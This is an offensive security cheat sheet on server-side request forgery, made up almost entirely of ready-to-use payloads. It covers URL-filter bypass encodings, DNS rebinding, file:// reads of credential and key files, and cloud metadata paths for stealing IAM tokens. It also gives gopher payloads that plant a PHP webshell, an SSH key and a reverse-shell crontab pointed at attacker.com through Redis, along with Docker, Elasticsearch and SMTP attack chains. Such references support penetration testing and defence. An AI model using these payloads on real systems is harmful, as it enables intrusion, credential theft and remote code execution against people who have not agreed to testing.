# Server-Side Request Forgery (SSRF)

> Server-Side Request Forgery (SSRF) is a vulnerability that allows an attacker to induce the server-side application to make HTTP requests to an arbitrary domain of the attacker's choosing. SSRF can be used to access internal services behind firewalls, read local files, interact with cloud metadata services, scan internal networks, and in some cases achieve remote code execution.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
* [Basic SSRF](#basic-ssrf)
* [Blind SSRF](#blind-ssrf)
* [URL Bypass Techniques](#url-bypass-techniques)
    * [Localhost Bypass](#localhost-bypass)
    * [IP Address Encoding](#ip-address-encoding)
    * [DNS Rebinding](#dns-rebinding)
    * [Domain Tricks](#domain-tricks)
    * [URL Parser Confusion](#url-parser-confusion)
    * [Redirect-Based Bypass](#redirect-based-bypass)
    * [IPv6 Bypass](#ipv6-bypass)
* [Protocol Smuggling](#protocol-smuggling)
    * [File Protocol](#file-protocol)
    * [Gopher Protocol](#gopher-protocol)
    * [Dict Protocol](#dict-protocol)
    * [Other Protocols](#other-protocols)
* [Cloud Metadata Exploitation](#cloud-metadata-exploitation)
    * [AWS EC2 Metadata](#aws-ec2-metadata)
    * [Google Cloud (GCP)](#google-cloud-gcp)
    * [Microsoft Azure](#microsoft-azure)
    * [DigitalOcean](#digitalocean)
    * [Oracle Cloud](#oracle-cloud)
    * [Alibaba Cloud](#alibaba-cloud)
    * [Kubernetes](#kubernetes)
* [SSRF via Application Features](#ssrf-via-application-features)
    * [PDF Generation](#pdf-generation)
    * [Image Processing](#image-processing)
    * [Webhooks and Callbacks](#webhooks-and-callbacks)
    * [File Import/Export](#file-importexport)
    * [URL Preview and Unfurling](#url-preview-and-unfurling)
* [SSRF to RCE Chains](#ssrf-to-rce-chains)
    * [Redis](#redis)
    * [Memcached](#memcached)
    * [SMTP](#smtp)
    * [FastCGI / PHP-FPM](#fastcgi--php-fpm)
    * [Elasticsearch](#elasticsearch)
    * [Docker API](#docker-api)
* [Internal Network Scanning](#internal-network-scanning)
* [Filter Bypass Techniques](#filter-bypass-techniques)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [SSRFmap](https://github.com/swisskyrepo/SSRFmap) | Automated SSRF fuzzer and exploitation tool |
| [Gopherus](https://github.com/tarunkant/Gopherus) | Generate gopher:// payloads for SSRF exploitation |
| [Interactsh](https://github.com/projectdiscovery/interactsh) | OOB interaction server for blind SSRF detection |
| [Collaborator Everywhere](https://portswigger.net/bappstore/2c5d5e2e55344048a1c3b55bcbf79d1d) | Burp extension for injecting OOB payloads everywhere |
| [SSRF Sheriff](https://github.com/teknogeek/ssrf-sheriff) | SSRF detection tool |
| [ground-control](https://github.com/jobertabma/ground-control) | Scripts for OOB DNS/HTTP callbacks |
| [ip-deception](https://github.com/doyensec/ip-deception) | IP address encoding/obfuscation tool |

## Methodology

1. Identify input points where the server fetches external resources: URL parameters, file imports, webhooks, integrations, PDF/image generators, link previews
2. Test basic connectivity: submit `http://burpcollaborator.net` or `http://INTERACTSH_ID.oast.fun` to detect blind SSRF
3. Test localhost access: try `http://127.0.0.1`, `http://localhost`, various encodings
4. Probe internal network: scan common ports on `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`
5. Target cloud metadata: `http://169.254.169.254/latest/meta-data/`
6. Attempt protocol smuggling: `gopher://`, `file://`, `dict://`
7. Escalate: chain SSRF with internal service exploitation for RCE

```ps1
# Quick SSRF test with Burp Collaborator
curl "https://target.com/fetch?url=http://COLLABORATOR_ID.burpcollaborator.net"

# Test for file read
curl "https://target.com/fetch?url=file:///etc/passwd"

# Test cloud metadata
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/"

# SSRFmap automated exploitation
python3 ssrfmap.py -r request.txt -p url -m readfiles
python3 ssrfmap.py -r request.txt -p url -m portscan
```

## Basic SSRF

```ps1
# Full response SSRF — server returns fetched content
https://target.com/fetch?url=http://internal-server.local/admin
https://target.com/proxy?page=http://127.0.0.1:8080/
https://target.com/load?img=http://192.168.1.1/

# Common vulnerable parameters
?url=
?uri=
?page=
?src=
?source=
?dest=
?redirect=
?link=
?feed=
?host=
?site=
?path=
?to=
?out=
?callback=
?domain=
?return=
?next=
?data=
?reference=
?img=
?image=
?load=
?fetch=
?proxy=
```

## Blind SSRF

Blind SSRF occurs when the server fetches the resource but doesn't return the response content. Detection requires out-of-band (OOB) techniques.

```ps1
# OOB detection via DNS
https://target.com/fetch?url=http://UNIQUE_ID.burpcollaborator.net
https://target.com/fetch?url=http://UNIQUE_ID.oast.fun
https://target.com/fetch?url=http://UNIQUE_ID.interact.sh

# OOB detection via HTTP
https://target.com/fetch?url=http://attacker-server.com/ssrf-callback

# Time-based detection (slow internal host vs fast external)
https://target.com/fetch?url=http://10.0.0.1:22/   (SSH — may hang)
https://target.com/fetch?url=http://10.0.0.1:81/   (closed port — fast error)

# Distinguish open vs closed ports by response time/error
# Open port: timeout or specific error
# Closed port: immediate connection refused
```

## URL Bypass Techniques

### Localhost Bypass

```ps1
# Standard localhost
http://127.0.0.1
http://localhost
http://0.0.0.0
http://0

# Short forms
http://127.1
http://127.0.1
http://2130706433        # Decimal notation: 127*256^3 + 1
http://017700000001      # Octal notation
http://0x7f000001        # Hex notation

# IPv6 localhost
http://[::1]
http://[0000::1]
http://[::ffff:127.0.0.1]
http://[0:0:0:0:0:ffff:127.0.0.1]

# CNAME/A record pointing to 127.0.0.1
http://localtest.me
http://spoofed.burpcollaborator.net  # Set A record to 127.0.0.1
http://127.0.0.1.nip.io
http://www.oast.fun                   # Configure DNS to resolve to internal
```

### IP Address Encoding

```ps1
# Target: 169.254.169.254 (cloud metadata)

# Decimal encoding
http://2852039166             # 169*256^3 + 254*256^2 + 169*256 + 254

# Hex encoding
http://0xa9fea9fe

# Octal encoding
http://0251.0376.0251.0376
http://0251.254.0251.254     # Mixed octal/decimal

# Hex with dots
http://0xa9.0xfe.0xa9.0xfe

# Overflow (256+ wraps in some parsers)
http://169.254.169.254.0
http://425.510.425.510       # 169+256=425, 254+256=510

# Mixed notation
http://0xa9.254.0xa9.254     # Hex + decimal
http://0251.0xfe.0251.0xfe   # Octal + hex

# Target: 10.0.0.1
http://167772161             # Decimal: 10*256^3 + 0 + 0 + 1
http://0x0a000001            # Hex
http://012.0.0.1             # Octal

# Target: 192.168.1.1
http://3232235777            # Decimal
http://0xc0a80101            # Hex
http://0300.0250.01.01       # Octal
```

### DNS Rebinding

DNS rebinding exploits the gap between DNS resolution and actual HTTP connection:

```ps1
# 1. Attacker controls DNS for evil.com
# 2. First DNS query returns attacker's IP (passes allowlist check)
# 3. Second DNS query returns 127.0.0.1 (actual request hits localhost)

# Tools for DNS rebinding:
# - rbndr.us: free DNS rebinding service
#   http://7f000001.c0a80101.rbndr.us  → alternates between 127.0.0.1 and 192.168.1.1
# - Singularity: https://github.com/nccgroup/singularity
# - whonow: https://github.com/brannondorsey/whonow

# Using rbndr.us
# First resolve: 169.254.169.254, Second resolve: target's server IP
http://A9FEA9FE.DEADBEEF.rbndr.us/latest/meta-data/

# Using whonow (self-hosted)
# Returns 1.2.3.4 for the first query, 169.254.169.254 for subsequent
# A record: 1.2.3.4.169.254.169.254.forever.whonow.attacker.com
```

### Domain Tricks

```ps1
# Subdomain or URL containing allowed domain
http://target.com.attacker.com
http://attacker.com/target.com
http://target.com@attacker.com
http://target.com%40attacker.com

# Using @ to set auth credentials (user:pass@host)
http://anything@127.0.0.1
http://target.com@127.0.0.1

# Wildcard DNS services
http://127.0.0.1.nip.io
http://10.0.0.1.nip.io
http://192.168.1.1.sslip.io
http://169.254.169.254.nip.io
http://127.0.0.1.xip.io

# Enclosed alphanumeric
# Uses Unicode characters that look like ASCII but aren't blocked
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ
http://①②⑦.⓪.⓪.①
```

### URL Parser Confusion

Different URL parsers (Python urllib vs Go net/url vs Java URL vs PHP parse_url) handle edge cases differently:

```ps1
# Backslash confusion
http://attacker.com\@target.com

# Fragment confusion
http://target.com#@attacker.com
http://attacker.com/#http://target.com

# Double URL encoding
http://%32%31%36%2e%35%38%2e%32%31%34%2e%32%32%37  # 216.58.214.227

# URL with credentials
http://user:password@127.0.0.1/

# Combining techniques
http://127.0.0.1:80\@target.com/
http://target.com%23@127.0.0.1/

# Different port
http://127.0.0.1:80
http://127.0.0.1:443
http://127.0.0.1:8080
http://127.0.0.1:3000
http://127.0.0.1:9200   # Elasticsearch
http://127.0.0.1:6379   # Redis
http://127.0.0.1:11211  # Memcached
```

### Redirect-Based Bypass

If the target follows redirects, host a redirect on your server:

```python
# redirect.py — simple HTTP redirect server
from http.server import HTTPServer, BaseHTTPRequestHandler

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()

HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
```

```ps1
# Submit your redirect server URL
https://target.com/fetch?url=http://attacker.com:8080/redirect

# Using URL shorteners
https://target.com/fetch?url=https://tinyurl.com/YOUR_REDIRECT

# Meta refresh redirect
# Host an HTML page with: <meta http-equiv="refresh" content="0;url=http://169.254.169.254/">
```

### IPv6 Bypass

```ps1
# IPv6 representations of localhost
http://[::1]
http://[0000:0000:0000:0000:0000:0000:0000:0001]
http://[::ffff:127.0.0.1]
http://[0:0:0:0:0:ffff:7f00:0001]

# IPv6 with port
http://[::1]:80
http://[::1]:8080

# IPv4-mapped IPv6 for internal IPs
http://[::ffff:169.254.169.254]
http://[::ffff:10.0.0.1]
http://[::ffff:192.168.1.1]

# IPv6 zone ID (may confuse parsers)
http://[::1%25]
http://[::1%2500]
```

## Protocol Smuggling

### File Protocol

```ps1
# Read local files
file:///etc/passwd
file:///etc/shadow
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/net/arp
file:///proc/net/tcp
file:///proc/net/fib_trie
file:///home/user/.ssh/id_rsa
file:///home/user/.bash_history
file:///var/log/apache2/access.log
file:///root/.ssh/authorized_keys

# Windows paths
file:///C:/Windows/win.ini
file:///C:/Windows/System32/drivers/etc/hosts
file:///C:/inetpub/wwwroot/web.config
file:///C:/Users/Administrator/.ssh/id_rsa

# Read application source code
file:///var/www/html/index.php
file:///opt/app/config.yml
file:///app/.env
file:///proc/self/cwd/app.py
```

### Gopher Protocol

Gopher allows sending arbitrary TCP data, making it ideal for attacking internal services:

```ps1
# Gopher URL format:
# gopher://HOST:PORT/_<URL-ENCODED-DATA>
# The first character after _ is consumed as the gopher item type

# Generate payloads with Gopherus
python3 gopherus.py --exploit redis
python3 gopherus.py --exploit mysql
python3 gopherus.py --exploit fastcgi
python3 gopherus.py --exploit smtp
python3 gopherus.py --exploit zabbix

# Manual gopher payload for Redis (write webshell)
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0AFLUSHALL%0D%0A%2A3%0D%0A%243%0D%0ASET%0D%0A%241%0D%0A1%0D%0A%2434%0D%0A%0A%0A%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%3F%3E%0A%0A%0D%0A%2A4%0D%0A%246%0D%0ACONFIG%0D%0A%243%0D%0ASET%0D%0A%243%0D%0Adir%0D%0A%2413%0D%0A%2Fvar%2Fwww%2Fhtml%0D%0A%2A4%0D%0A%246%0D%0ACONFIG%0D%0A%243%0D%0ASET%0D%0A%2410%0D%0Adbfilename%0D%0A%249%0D%0Ashell.php%0D%0A%2A1%0D%0A%244%0D%0ASAVE%0D%0A

# Gopher to send SMTP email
gopher://127.0.0.1:25/_HELO%20attacker%0D%0AMAIL%20FROM%3A%3Cattacker%40evil.com%3E%0D%0ARCPT%20TO%3A%3Cvictim%40target.com%3E%0D%0ADATA%0D%0ASubject%3A%20SSRF%20Test%0D%0A%0D%0AThis%20is%20a%20test.%0D%0A.%0D%0AQUIT
```

### Dict Protocol

```ps1
# Dict protocol — sends single-line commands to TCP services
dict://127.0.0.1:6379/INFO
dict://127.0.0.1:6379/CONFIG%20GET%20*
dict://127.0.0.1:11211/stats

# Redis via dict
dict://127.0.0.1:6379/SET%20pwned%20true
dict://127.0.0.1:6379/CONFIG%20SET%20dir%20/var/www/html
dict://127.0.0.1:6379/CONFIG%20SET%20dbfilename%20shell.php
```

### Other Protocols

```ps1
# TFTP (send data to attacker)
tftp://attacker.com/TESTSSRF

# LDAP
ldap://127.0.0.1:389/%0astats%0aquit
ldap://attacker.com/

# SSH / Netcat banner grab
http://127.0.0.1:22/   # Returns SSH banner
http://127.0.0.1:3306/  # Returns MySQL banner

# FTP
ftp://127.0.0.1/

# Jar protocol (Java applications)
jar:http://attacker.com/evil.jar!/
```

## Cloud Metadata Exploitation

### AWS EC2 Metadata

```ps1
# IMDSv1 (no token required)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/local-ipv4
http://169.254.169.254/latest/meta-data/public-ipv4
http://169.254.169.254/latest/meta-data/ami-id
http://169.254.169.254/latest/meta-data/instance-id
http://169.254.169.254/latest/meta-data/network/interfaces/macs/
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/dynamic/instance-identity/document

# IMDSv2 (requires token — harder to exploit via SSRF)
# Step 1: Get token (requires PUT method + custom header)
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
# Step 2: Use token
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/

# Key targets in AWS metadata:
# 1. IAM role credentials (AccessKeyId, SecretAccessKey, Token)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# → Returns role name, then:
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# → Returns temporary AWS credentials

# 2. User data (may contain secrets, startup scripts)
http://169.254.169.254/latest/user-data

# ECS Task metadata (containers)
http://169.254.170.2/v2/credentials/GUID
# GUID found in environment variable AWS_CONTAINER_CREDENTIALS_RELATIVE_URI

# Lambda environment (via file read)
file:///proc/self/environ
# Contains AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN
```

### Google Cloud (GCP)

```ps1
# GCP metadata (requires Metadata-Flavor: Google header — may work via redirect)
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/

# Access token
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Project info
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/project/numeric-project-id

# Instance info
http://metadata.google.internal/computeMetadata/v1/instance/hostname
http://metadata.google.internal/computeMetadata/v1/instance/zone
http://metadata.google.internal/computeMetadata/v1/instance/machine-type
http://metadata.google.internal/computeMetadata/v1/instance/network-interfaces/0/ip
http://metadata.google.internal/computeMetadata/v1/instance/attributes/

# Service account
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes

# Kubernetes on GKE
http://metadata.google.internal/computeMetadata/v1/instance/attributes/kube-env

# Note: GCP requires "Metadata-Flavor: Google" header
# Bypass: use a redirect from your server that adds the header
# Or if the SSRF library follows redirects and preserves headers
```

### Microsoft Azure

```ps1
# Azure IMDS (requires Metadata: true header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01

# Access tokens
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net

# Subscription and resource info
http://169.254.169.254/metadata/instance/compute/subscriptionId?api-version=2021-02-01&format=text
http://169.254.169.254/metadata/instance/compute/resourceGroupName?api-version=2021-02-01&format=text

# Network info
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01

# Azure App Service (different endpoint)
http://169.254.130.1/
# Environment variables contain connection strings, secrets
```

### DigitalOcean

```ps1
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/hostname
http://169.254.169.254/metadata/v1/region
http://169.254.169.254/metadata/v1/interfaces/private/0/ipv4/address
http://169.254.169.254/metadata/v1/dns/nameservers
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/floating_ip/ipv4/active
```

### Oracle Cloud

```ps1
http://169.254.169.254/opc/v1/instance/
http://169.254.169.254/opc/v1/instance/metadata/
http://169.254.169.254/opc/v2/instance/
```

### Alibaba Cloud

```ps1
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/instance-id
http://100.100.100.200/latest/meta-data/hostname
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://100.100.100.200/latest/meta-data/ram/security-credentials/ROLE_NAME
http://100.100.100.200/latest/user-data
```

### Kubernetes

```ps1
# Kubernetes API server
https://kubernetes.default.svc/
https://kubernetes.default.svc/api/v1/namespaces
https://kubernetes.default.svc/api/v1/pods
https://kubernetes.default.svc/api/v1/secrets

# Service account token (mount path)
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
file:///var/run/secrets/kubernetes.io/serviceaccount/namespace

# Kubelet API
http://127.0.0.1:10250/pods
http://127.0.0.1:10255/pods     # Read-only port

# etcd (if exposed)
http://127.0.0.1:2379/v2/keys/
http://127.0.0.1:2379/v2/keys/?recursive=true

# Helm Tiller (legacy)
http://tiller-deploy.kube-system:44134
```

## SSRF via Application Features

### PDF Generation

PDF generators (wkhtmltopdf, Puppeteer, WeasyPrint, Prince XML) often fetch URLs:

```html
<!-- Inject into HTML that gets rendered to PDF -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>

<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">

<link rel="stylesheet" href="http://169.254.169.254/latest/meta-data/">

<script>
  x = new XMLHttpRequest();
  x.open("GET", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", false);
  x.send();
  document.write("<pre>" + x.responseText + "</pre>");
</script>

<!-- Read local files via PDF -->
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<object data="file:///etc/passwd"></object>
<embed src="file:///etc/passwd">

<!-- SVG-based SSRF in PDF -->
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" width="800" height="600"/>
</svg>

<!-- CSS-based exfiltration -->
<style>
  @font-face { font-family: a; src: url(http://169.254.169.254/latest/meta-data/); }
</style>
```

### Image Processing

```ps1
# ImageMagick SSRF via SVG
# Save as payload.svg:
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">
  <image xlink:href="http://169.254.169.254/latest/meta-data/" width="200" height="200"/>
</svg>

# ImageMagick SSRF via MVG
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'http://169.254.169.254/latest/meta-data/'
pop graphic-context

# ImageMagick CVE-2016-3714 (ImageTragick)
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/)'
pop graphic-context

# LibreOffice SSRF (via document conversion)
# In an ODT/DOCX: embed an external resource reference
```

### Webhooks and Callbacks

```ps1
# Webhook URL fields in applications
# - CI/CD pipelines (Jenkins, GitLab, GitHub Actions)
# - Slack/Discord/Teams integrations
# - Payment notifications (Stripe, PayPal)
# - API monitoring callbacks

# Submit internal URLs as webhook endpoints
Webhook URL: http://127.0.0.1:8080/admin
Callback URL: http://169.254.169.254/latest/meta-data/
Notification URL: http://internal-service.local/api/v1/secrets
```

### File Import/Export

```ps1
# XML with external entities (XXE → SSRF)
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&xxe;</data>

# XLSX/DOCX (XML-based formats) with external references
# In xl/worksheets/sheet1.xml or word/document.xml

# CSV injection with SSRF
=IMPORTXML("http://169.254.169.254/latest/meta-data/","//")
=WEBSERVICE("http://169.254.169.254/latest/meta-data/")
```

### URL Preview and Unfurling

```ps1
# Chat applications, social media, link aggregators
# Submit URLs in messages/posts to trigger server-side fetch

# In Slack/Discord/Teams message:
http://169.254.169.254/latest/meta-data/

# In forum posts or comments
[Click here](http://internal-server.local:8080/admin)

# Open Graph / Twitter Card fetching
# Applications that parse og:image, og:url tags
```

## SSRF to RCE Chains

### Redis

```ps1
# Write webshell via Redis (unauthenticated)
# Using gopher protocol:
gopher://127.0.0.1:6379/_FLUSHALL%0D%0ASET%20shell%20%22%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%3F%3E%22%0D%0ACONFIG%20SET%20dir%20%2Fvar%2Fwww%2Fhtml%2F%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASAVE%0D%0A

# Write SSH key via Redis
gopher://127.0.0.1:6379/_FLUSHALL%0D%0ASET%20sshkey%20%22%0A%0Assh-rsa%20AAAA...YOUR_PUBLIC_KEY...%20attacker%40evil%0A%0A%22%0D%0ACONFIG%20SET%20dir%20%2Froot%2F.ssh%2F%0D%0ACONFIG%20SET%20dbfilename%20authorized_keys%0D%0ASAVE%0D%0A

# Write crontab via Redis
gopher://127.0.0.1:6379/_FLUSHALL%0D%0ASET%20cron%20%22%0A%0A%2A%2F1%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fattacker.com%2F4444%200%3E%261%0A%0A%22%0D%0ACONFIG%20SET%20dir%20%2Fvar%2Fspool%2Fcron%2Fcrontabs%2F%0D%0ACONFIG%20SET%20dbfilename%20root%0D%0ASAVE%0D%0A

# Redis Lua RCE (if EVAL is available)
gopher://127.0.0.1:6379/_EVAL%20%22return%20io.popen('id')%3Aread('*a')%22%200%0D%0A
```

### Memcached

```ps1
# Memcached runs on port 11211, no auth by default
# Read stats
gopher://127.0.0.1:11211/_stats%0D%0A

# Dump keys
gopher://127.0.0.1:11211/_stats%20slabs%0D%0Astats%20cachedump%201%20100%0D%0A

# If application deserializes Memcached values → inject serialized payload
# Set a key with serialized PHP/Python/Java object
gopher://127.0.0.1:11211/_set%20session%3Aadmin%200%203600%204%0D%0ATEST%0D%0A
```

### SMTP

```ps1
# Send email via internal SMTP (port 25)
gopher://127.0.0.1:25/_HELO%20attacker.com%0D%0AMAIL%20FROM%3A%3Cattacker%40evil.com%3E%0D%0ARCPT%20TO%3A%3Cadmin%40target.com%3E%0D%0ADATA%0D%0ASubject%3A%20Password%20Reset%0D%0AFrom%3A%20admin%40target.com%0D%0A%0D%0AClick%20here%20to%20reset%3A%20http%3A%2F%2Fattacker.com%2Fphish%0D%0A.%0D%0AQUIT%0D%0A
```

### FastCGI / PHP-FPM

```ps1
# PHP-FPM typically on port 9000 (unix socket or TCP)
# Use Gopherus to generate payload:
python3 gopherus.py --exploit fastcgi /var/www/html/index.php

# The payload executes arbitrary PHP code via PHP_VALUE settings
# Sets: auto_prepend_file = php://input
# Then sends PHP code in the body

# Manual FastCGI payload (via gopher):
gopher://127.0.0.1:9000/_<URL-ENCODED-FASTCGI-BINARY-DATA>
```

### Elasticsearch

```ps1
# Elasticsearch default port 9200
# Read cluster info
http://127.0.0.1:9200/
http://127.0.0.1:9200/_cluster/health
http://127.0.0.1:9200/_cat/indices
http://127.0.0.1:9200/_nodes

# Dump data
http://127.0.0.1:9200/_search?q=*
http://127.0.0.1:9200/INDEX_NAME/_search?q=password

# Groovy script execution (ES < 1.4.3)
http://127.0.0.1:9200/_search?source=%7B%22query%22%3A%7B%22match_all%22%3A%7B%7D%7D%2C%22script_fields%22%3A%7B%22cmd%22%3A%7B%22script%22%3A%22import%20java.util.*;import%20java.io.*;String%20str%20=%20%27%27;BufferedReader%20br%20=%20new%20BufferedReader(new%20InputStreamReader(Runtime.getRuntime().exec(%27id%27).getInputStream()));while%20((str%20=%20br.readLine())%20!=%20null)%7Boutput%20+=%20str%7D;output%22%7D%7D%7D
```

### Docker API

```ps1
# Docker API default: unix socket or TCP port 2375/2376
http://127.0.0.1:2375/version
http://127.0.0.1:2375/containers/json
http://127.0.0.1:2375/images/json

# Create container with host mount → RCE
# POST /containers/create with bind mount of host filesystem
gopher://127.0.0.1:2375/_POST%20/containers/create%20HTTP/1.1%0D%0AHost%3A%20127.0.0.1%0D%0AContent-Type%3A%20application/json%0D%0AContent-Length%3A%20XXX%0D%0A%0D%0A%7B%22Image%22%3A%22alpine%22%2C%22Cmd%22%3A%5B%22%2Fbin%2Fsh%22%2C%22-c%22%2C%22cat%20%2Fmnt%2Fetc%2Fshadow%22%5D%2C%22Binds%22%3A%5B%22%2F%3A%2Fmnt%22%5D%7D
```

## Internal Network Scanning

```ps1
# Port scanning via SSRF time/error differences
# Open port: timeout or specific error after delay
# Closed port: immediate connection refused

# Scan common ports on internal hosts
for port in 21 22 23 25 80 443 445 3306 5432 6379 8080 8443 9200 11211 27017; do
  echo "http://10.0.0.1:$port"
done

# Subnet scanning
for i in $(seq 1 255); do
  echo "http://192.168.1.$i:80/"
done

# Identify internal services by response content/banner
http://10.0.0.1:22/     # SSH banner
http://10.0.0.1:80/     # HTTP server
http://10.0.0.1:3306/   # MySQL greeting
http://10.0.0.1:6379/   # Redis +PONG
http://10.0.0.1:9200/   # Elasticsearch JSON
http://10.0.0.1:27017/  # MongoDB
http://10.0.0.1:5984/   # CouchDB

# Common internal hostnames to try
http://localhost/
http://admin.internal/
http://jenkins.internal/
http://gitlab.internal/
http://grafana.internal/
http://kibana.internal/
http://consul.internal:8500/
http://vault.internal:8200/
```

## Filter Bypass Techniques

```ps1
# Combining multiple bypass techniques

# 1. Allowed domain + open redirect → internal access
https://target.com/redirect?url=http://169.254.169.254/

# 2. DNS rebinding + cache race
# Configure DNS with low TTL, alternating between allowed IP and target IP

# 3. URL shortener chains
http://bit.ly/XXXX → http://tinyurl.com/YYYY → http://169.254.169.254/

# 4. CRLF injection in URL → HTTP header injection
http://target.com/fetch?url=http://attacker.com/%0D%0AHost:%20169.254.169.254

# 5. Unicode normalization
# ① ⑫⑦ . ⓪ . ⓪ . ① → 127.0.0.1 after normalization

# 6. Register domain resolving to internal IP
# Register: internal.attacker.com → A record: 169.254.169.254

# 7. Jar protocol wrapping (Java)
jar:http://attacker.com/evil.jar!/file.txt

# 8. Netdoc protocol (Java)
netdoc:///etc/passwd

# 9. Data URI (some parsers)
data://text/html,<script>fetch('http://169.254.169.254/')</script>

# 10. SNI-based routing bypass
# If the proxy routes by SNI, use an allowed SNI but resolve to internal IP
```

## References

* [PortSwigger - Server-Side Request Forgery (SSRF)](https://portswigger.net/web-security/ssrf)
* [OWASP - Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
* [PayloadsAllTheThings - Server Side Request Forgery](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
* [HackTricks - SSRF](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery)
* [A New Era of SSRF - Orange Tsai](https://blog.orange.tw/2017/07/how-i-chained-4-vulnerabilities-on.html)
* [Cloud Metadata Dictionary](https://gist.github.com/BuffaloWill/fa96693af67e3a3dd3fb)
* [Gopherus - GitHub](https://github.com/tarunkant/Gopherus)
* [SSRFmap - GitHub](https://github.com/swisskyrepo/SSRFmap)
* [DNS Rebinding - Singularity](https://github.com/nccgroup/singularity)
